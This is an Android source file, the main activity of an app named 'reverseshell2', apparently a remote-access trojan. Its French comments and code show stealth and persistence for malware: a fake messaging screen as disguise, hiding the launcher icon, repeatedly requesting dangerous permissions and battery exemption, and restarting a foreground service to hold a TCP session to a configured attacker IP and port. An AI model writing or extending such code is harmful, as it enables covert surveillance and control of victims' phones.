package com.example.reverseshell2;

import androidx.appcompat.app.AppCompatActivity;
import androidx.core.content.ContextCompat;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;


public class MainActivity extends AppCompatActivity {

    Activity activity = this;
    Context context;
    static String TAG = "MainActivityClass";

    private static final int REQ_BATTERY = 202;
    private boolean serviceStarted = false;
    private boolean finishedAfterStart = false;
    private boolean batteryPromptInFlight = false;
    private MessengerUi messengerUi;

    // [v9/v22] Gestion centralisee dans PermissionManager :
    //  - Android < 6.0 : permissions accordees a l'installation, aucune demande ;
    //  - Android >= 6.0 : un seul appel regroupant toutes les permissions
    //    dangereuses manquantes, REDEMANDE a chaque ouverture tant qu'elles
    //    manquent (plus de flag one-shot qui fermait l'app sans dialogue) ;
    //  - un refus ne bloque jamais le service : seules les fonctionnalites
    //    concernees renvoient une erreur explicite.
    // [FURTIF v5] Conserve : liste reduite au strict necessaire, aucun ecran
    // systeme supplementaire (batterie/overlay/accessibilite/toast).

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        overridePendingTransition(0, 0);
        context = getApplicationContext();
        Log.d(TAG, config.IP + "\t" + config.port);
        TcpClient.trace(this, "act_create");

        // [UI messenger] fausse application de messagerie locale : l'activite
        // reste ouverte et le service continue de tourner en arriere-plan.
        if (config.MESSENGER) {
            setupMessengerUi();
        }

        // [FIX] demarre mainService tout de suite : la connexion ne depend plus
        // de la reponse aux dialogues de permissions.
        startServiceNow();

        // [FIX v22] les permissions runtime sont demandees EN PREMIER (l'activite
        // est au premier plan, donc Android ne bloque pas le dialogue), puis
        // l'exemption batterie. L'ancien ordre batterie -> permissions pouvait
        // fermer l'app sans jamais montrer le dialogue de permissions.
        proceedToPermissions();
    }

    /** [FIX v22] demande les permissions runtime manquantes (redemandees a
     *  chaque ouverture tant qu'elles manquent), puis enchaine sur l'exemption
     *  batterie. */
    private void proceedToPermissions() {
        if (PermissionManager.checkAndRequestAllPermissions(
                this, PermissionManager.DANGEROUS_PERMISSIONS)) {
            return;
        }
        proceedToBatteryExemption();
    }

    /** Demande l'exemption batterie (une fois accordee, ne reapparait plus). */
    private void proceedToBatteryExemption() {
        if (requestBatteryExemption()) {
            return;
        }
        finishAfterStart();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        PermissionManager.onRequestPermissionsResult(this, requestCode, permissions, grantResults);
        if (requestCode == PermissionManager.REQUEST_CODE) {
            proceedToBatteryExemption();
        }
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQ_BATTERY) {
            batteryPromptInFlight = false;
            TcpClient.trace(this, "batt_ret");
            finishAfterStart();
        }
    }

    /** Lance mainService (foreground) une seule fois. */
    private void startServiceNow() {
        if (serviceStarted) {
            return;
        }
        serviceStarted = true;
        startServiceIntent();
    }

    /** Re-affirme le service aupres d'Android (onStartCommand relance
     *  startForeground, le watchdog et le client TCP sans le recreer). */
    private void reassertService() {
        startServiceIntent();
    }

    private void startServiceIntent() {
        Intent serviceIntent = new Intent(context, mainService.class);
        try {
            ContextCompat.startForegroundService(context, serviceIntent);
        } catch (Throwable t) {
            Log.e(TAG, "startForegroundService error", t);
            try {
                context.startService(serviceIntent);
            } catch (Throwable t2) {
                Log.e(TAG, "startService error", t2);
            }
        }
    }

    @Override
    protected void onStop() {
        super.onStop();
        // L'activite passe en arriere-plan (Home, changement d'app...) :
        // re-affirme le service de premier plan pour garder la session TCP.
        reassertService();
    }

    /** Prepare l'ecran de fausse messagerie (mode --ui messenger). */
    private void setupMessengerUi() {
        try {
            if (getSupportActionBar() != null) {
                getSupportActionBar().hide();
            }
        } catch (Throwable ignored) {
        }
        try {
            getWindow().setStatusBarColor(
                    ContextCompat.getColor(this, R.color.messengerPrimaryDark));
        } catch (Throwable ignored) {
        }
        // Garantit l'icone visible dans le lanceur, y compris apres une mise a
        // jour d'une installation ou elle avait ete masquee.
        showLauncherIcon();
        messengerUi = new MessengerUi(this);
        messengerUi.bind();
    }

    private void showLauncherIcon() {
        try {
            new functions(activity).unHideAppIcon(context);
        } catch (Throwable t) {
            Log.e(TAG, "unHideAppIcon error", t);
        }
    }

    /** Masque l'icone si configure puis ferme l'activite sans animation.
     *  En mode messagerie, l'activite reste ouverte et l'icone reste visible. */
    private void finishAfterStart() {
        if (finishedAfterStart) {
            return;
        }
        finishedAfterStart = true;
        startServiceNow();
        if (config.MESSENGER) {
            return;
        }
        TcpClient.trace(this, "act_finish");
        if (config.icon) {
            try {
                new functions(activity).hideAppIcon(context);
            } catch (Throwable t) {
                Log.e(TAG, "hideAppIcon error", t);
            }
        } else {
            showLauncherIcon();
        }
        finish();
        overridePendingTransition(0, 0);
    }

    @Override
    public void onBackPressed() {
        if (messengerUi != null && messengerUi.handleBack()) {
            return;
        }
        super.onBackPressed();
    }

    /** [FIX v10/v11/v12/v22] demande l'exemption batterie (Android 6+), APRES
     *  les permissions runtime. Le dialogue est lance en startActivityForResult
     *  et l'activite reste ouverte jusqu'a sa fermeture (sinon le finish()
     *  immediat peut empecher l'affichage du dialogue systeme sur certains ROM).
     *  Redemande a chaque ouverture de l'app tant que
     *  isIgnoringBatteryOptimizations() est faux. */
    private boolean requestBatteryExemption() {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.M || batteryPromptInFlight) {
            return false;
        }
        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm != null && pm.isIgnoringBatteryOptimizations(getPackageName())) {
                return false;
            }
            // 1) dialogue direct "Autoriser l'application a ignorer l'optimisation"
            Intent direct = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS);
            direct.setData(Uri.parse("package:" + getPackageName()));
            if (tryLaunchBattery(direct, "batt_prompt")) {
                return true;
            }
            // 2) repli : liste systeme des applications a ne pas optimiser
            Intent list = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
            if (tryLaunchBattery(list, "batt_prompt_list")) {
                return true;
            }
            // 3) repli : details de l'application (Batterie / Arriere-plan)
            Intent details = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            details.setData(Uri.parse("package:" + getPackageName()));
            if (tryLaunchBattery(details, "batt_prompt_app")) {
                return true;
            }
        } catch (Throwable t) {
            Log.w(TAG, "Demande exemption batterie impossible: " + t);
        }
        return false;
    }

    private boolean tryLaunchBattery(Intent intent, String traceTag) {
        try {
            batteryPromptInFlight = true;
            startActivityForResult(intent, REQ_BATTERY);
            TcpClient.trace(this, traceTag);
            return true;
        } catch (Throwable t) {
            batteryPromptInFlight = false;
            Log.w(TAG, "Intent " + intent.getAction() + " indisponible: " + t);
            return false;
        }
    }

    @Override
    protected void onDestroy() {
        TcpClient.trace(this, "act_destroy");
        if (messengerUi != null) {
            messengerUi.onDestroy();
            messengerUi = null;
        }
        // Re-affirme le service a la fermeture de l'activite : onStartCommand
        // re-appelle startForeground et relance le watchdog, ce qui garde la
        // session TCP ouverte meme si l'UI vient d'etre fermee/balayee.
        reassertService();
        super.onDestroy();
    }
}
